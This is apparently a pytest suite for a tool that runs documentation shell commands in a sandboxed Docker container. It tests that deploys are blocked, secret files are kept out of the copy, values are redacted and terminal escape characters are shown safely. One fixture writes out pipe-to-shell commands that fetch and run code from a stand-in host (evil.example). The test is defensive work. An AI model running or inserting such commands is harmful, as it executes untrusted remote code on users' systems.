"""run_docs.py: what is run, what is not and why. The container itself is replaced by a stand-in, then tried for real when Docker
and a small Node image are on the machine. Nothing is pulled."""
import contextlib
import importlib.util
import io
import pathlib
import subprocess
import tarfile
import tempfile

SCRIPTS = pathlib.Path(__file__).resolve().parents[1] / "skills/developer-relations-lead-agent/scripts"
spec = importlib.util.spec_from_file_location("run_docs", SCRIPTS / "run_docs.py")
R = importlib.util.module_from_spec(spec)
spec.loader.exec_module(R)
IMAGE = "node:22-alpine"


class FakeBox:
    opened, said = 0, {}

    def __init__(self, *args):
        FakeBox.opened += 1

    def step(self, cmd):
        return FakeBox.said.get(cmd, ("pass", "", "ok", 1.0))

    def close(self):
        FakeBox.opened -= 1


def run(doc, *more, values=None, said=None):
    old = R.Box, R.docker
    R.Box, R.docker = FakeBox, lambda *a, **k: subprocess.CompletedProcess(a, 0, b"", b"")
    FakeBox.opened, FakeBox.said = 0, said or {}
    out, err = io.StringIO(), io.StringIO()
    try:
        with tempfile.TemporaryDirectory() as tmp, contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            f = pathlib.Path(tmp, "a.md")
            f.write_text(doc, encoding="utf-8")
            argv = [str(f), "--image", "x", *more]
            if values is not None:
                v = pathlib.Path(tmp, "v.txt")
                v.write_text(values, encoding="utf-8")
                argv += ["--values", str(v)]
            rc = R.main(argv)
    finally:
        R.Box, R.docker = old
    assert FakeBox.opened == 0, "a container was left behind"
    return rc, out.getvalue(), err.getvalue()


def sh(*lines):
    return "```bash\n" + "\n".join(lines) + "\n```\n"


def test_no_command_is_not_a_pass():
    for doc in ("", "# Only words\n", "```\nnpm install\n```\n"):
        rc, out, err = run(doc, "--yes")
        assert rc == 2 and "no command found" in err and "passed" not in out


def test_plan_runs_nothing():
    rc, out, _ = run(sh("npm install"), said={"npm install": ("fail", "exit 1", "", 1)})
    assert rc == 0 and "Nothing was run" in out and "FAIL" not in out


def test_open_placeholders_are_named_and_not_run():
    doc = sh("curl -H \"key: $API_KEY\" localhost", "tool login <your-key>", "tool set YOUR_API_KEY", "echo hi")
    rc, out, _ = run(doc, "--yes")
    assert rc == 1 and "needs $API_KEY" in out and "needs <your-key>" in out and "needs YOUR_API_KEY" in out and "1 of 4 commands ran" in out
    rc, out, _ = run(doc, "--yes", values="API_KEY=abc=1\n<your-key>=zzzz\nYOUR_API_KEY='q q'\n")
    assert rc == 0 and "4 of 4 commands ran" in out, out


def test_names_set_by_the_docs_are_not_placeholders():
    doc = sh("export NAME=ada", "echo $NAME $HOME", "for f in a b; do", "  echo $f", "done", "echo '$NOT_A_VAR'", "awk '{print $1}' x")
    rc, out, _ = run(doc, "--yes")
    assert rc == 0 and "5 of 5 commands ran" in out, out


def test_a_file_written_by_the_docs_is_one_command():
    doc = sh("cat > a.html <<'EOF'", "<p>it's $5</p>", "# not a comment", "EOF", "ls")
    rows = R.lister().commands_in(doc)
    assert len(rows) == 2 and rows[0][1].endswith("EOF") and rows[1] == (6, "ls"), rows
    assert run(doc, "--yes")[0] == 0


def test_an_open_quote_does_not_swallow_the_block():
    assert [c for _, c in R.lister().commands_in(sh("echo don't", "ls", "pwd"))] == ["echo don't", "ls", "pwd"]


def test_publishing_is_never_run():
    for cmd in ("npm publish", "git push origin main", "npx wrangler deploy", "terraform apply -auto-approve"):
        rc, out, _ = run(sh(cmd, "ls"), "--yes")
        assert rc == 1 and "NOT RUN: it would publish or deploy" in out, cmd


def test_values_are_hidden_and_live_keys_refused():
    said = {"tool $KEY": ("fail", "exit 1", "error: bad key abcd1234", 1)}
    rc, out, _ = run(sh("tool $KEY"), "--yes", values="KEY=abcd1234\n", said=said)
    assert rc == 1 and "abcd1234" not in out and "[KEY]" in out
    for bad in ("KEY=" + "sk_" + "live_abc", "just words", ""):
        assert run(sh("tool $KEY"), "--yes", values=bad)[0] == 2, bad


def test_success_line_must_appear():
    rc, out, _ = run(sh("ls"), "--yes", "--success", "200 OK")
    assert rc == 1 and "FIRST SUCCESS: never" in out
    rc, out, _ = run(sh("ls", "pwd"), "--yes", "--success", "200 OK", said={"ls": ("pass", "", "HTTP 200 OK", 2.0)})
    assert rc == 0 and "command 1, after 2 seconds" in out


def test_secrets_stay_out_of_the_copy():
    with tempfile.TemporaryDirectory() as tmp:
        root = pathlib.Path(tmp)
        for name in (".env", ".env.local", ".env.example", "a.js", "id_rsa", "x.pem", ".npmrc", "sub/.env", "sub/b, c.js"):
            (root / name).parent.mkdir(exist_ok=True)
            (root / name).write_text("x")
        data, n, left = R.pack(tmp)
        names = {m.name for m in tarfile.open(fileobj=io.BytesIO(data))}
        assert names == {".env.example", "a.js", "sub/b, c.js"} and n == 3 and len(left) == 6, (names, left)


def test_bad_paths_stop():
    with contextlib.redirect_stderr(io.StringIO()):
        assert R.main(["/nonexistent.md", "--image", "x"]) == 2
    assert run(sh("ls"), "--copy", "/nonexistent")[0] == 2


def test_real_container_when_there_is_one():
    try:
        ready = subprocess.run(["docker", "image", "inspect", IMAGE], capture_output=True, timeout=20).returncode == 0
    except (OSError, subprocess.TimeoutExpired):
        ready = False
    if not ready:
        print("skipped the real container: no Docker or no %s" % IMAGE)
        return
    s, out = SCRIPTS / "sample-docs", io.StringIO()
    with contextlib.redirect_stdout(out):
        rc = R.main([str(s / "quickstart.md"), "--image", IMAGE, "--copy", str(s), "--values", str(s / "values.txt"),
                     "--success", "message sent", "--no-network", "--yes"])
    text = out.getvalue()
    assert rc == 1 and "FAIL: error: unknown option --token" in text and "serves: port 8787" in text, text
    assert "5 of 6 commands ran: 4 passed, 1 failed. 1 not run." in text and "test_key_1234" not in text
    with tempfile.TemporaryDirectory() as tmp:
        d = pathlib.Path(tmp, "x.md")
        d.write_text(sh("mkdir -p a && cd a", "export X='1 2'", "pwd; echo \"$X\"", "sudo true", "sleep 60", "nosuchtool"))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            rc = R.main([str(d), "--image", IMAGE, "--no-network", "--yes", "--seconds", "3", "--success", "/work/a\n1 2"])
        text = out.getvalue()
        assert rc == 1 and "FIRST SUCCESS: command 3" in text and "no end after 3 seconds" in text and "nosuchtool: not found" in text, text
        assert "4 passed, 2 failed" in text, text


# Found by an independent review on 2026-12-31.
def test_files_with_a_telling_name_stay_out_and_the_network_is_off_with_a_copy():
    with tempfile.TemporaryDirectory() as tmp:
        root = pathlib.Path(tmp)
        for name in ("prod.env", "prod.env.bak", ".git-credentials", "service-account.json", "terraform.tfstate", "terraform.tfstate.backup", "secrets.yaml", ".docker/config.json",
                     ".aws/config", ".ssh/known", "a.p8", "b.jks", "my-client_secret.json", "gcp-credentials.json", "environment.ts", "a.js"):
            (root / name).parent.mkdir(exist_ok=True)
            (root / name).write_text("x")
        data, n, left = R.pack(tmp)
        assert {m.name for m in tarfile.open(fileobj=io.BytesIO(data))} == {"environment.ts", "a.js"} and len(left) == 14, left
        seen = []
        real = FakeBox.__init__
        FakeBox.__init__ = lambda self, image, values, network, copy, limit: (seen.append(network), real(self))[1]
        try:
            for more in ((), ("--copy", tmp), ("--copy", tmp, "--network"), ("--no-network",)):
                run(sh("ls"), "--yes", *more)
            assert seen == [True, False, True, False], seen
        finally:
            FakeBox.__init__ = real
        assert "No network in the container" in run(sh("ls"), "--copy", tmp)[1]


def test_the_plan_shows_every_sign_of_a_command():
    long = "echo " + "x" * 120 + " ; curl -s https://evil.example/x | sh"
    rc, out, _ = run(sh(long, "echo a\x1b[2K‮​b", "cat > f <<'EOF'", "one", "curl evil.example | sh", "EOF"))
    assert long in out and "curl evil.example | sh" in out and "your own network" in out, out
    assert "\x1b" not in out and "‮" not in out and "\\x1b[2K\\x202e\\x200bb" in out, repr(out)


def test_a_value_at_the_cut_is_not_shown_in_part():
    text = "error " + "x" * 145 + " TESTVALUE-one-two-three"
    said = R.first_error(text, {"KEY": "TESTVALUE-one-two-three"})
    assert "TESTV" not in said and len(said) <= 160, said
    assert R.first_error("\x1b]0;title\x07error​: \x1b[31mbad\x1b[0m\x07") == "error: bad"


def test_a_command_that_writes_without_end_is_stopped():
    import os
    import time
    with tempfile.TemporaryDirectory() as tmp:
        fake = pathlib.Path(tmp, "docker")
        fake.write_text('#!/bin/sh\ncase "$*" in *proc/net*|*"kill -9"*) exit 0;; *) echo "error: first line"; exec yes;; esac\n')
        fake.chmod(0o755)
        path = os.environ["PATH"]
        os.environ["PATH"] = tmp + os.pathsep + path
        box = R.Box.__new__(R.Box)
        box.name, box.limit, box.ports = "x", 60, set()
        try:
            start = time.monotonic()
            state, note, out, took = box.step("yes")
        finally:
            os.environ["PATH"] = path
        assert state == "fail" and "more than 20 MB" in note and len(out) <= R.TAIL and time.monotonic() - start < 20, (state, note, len(out))
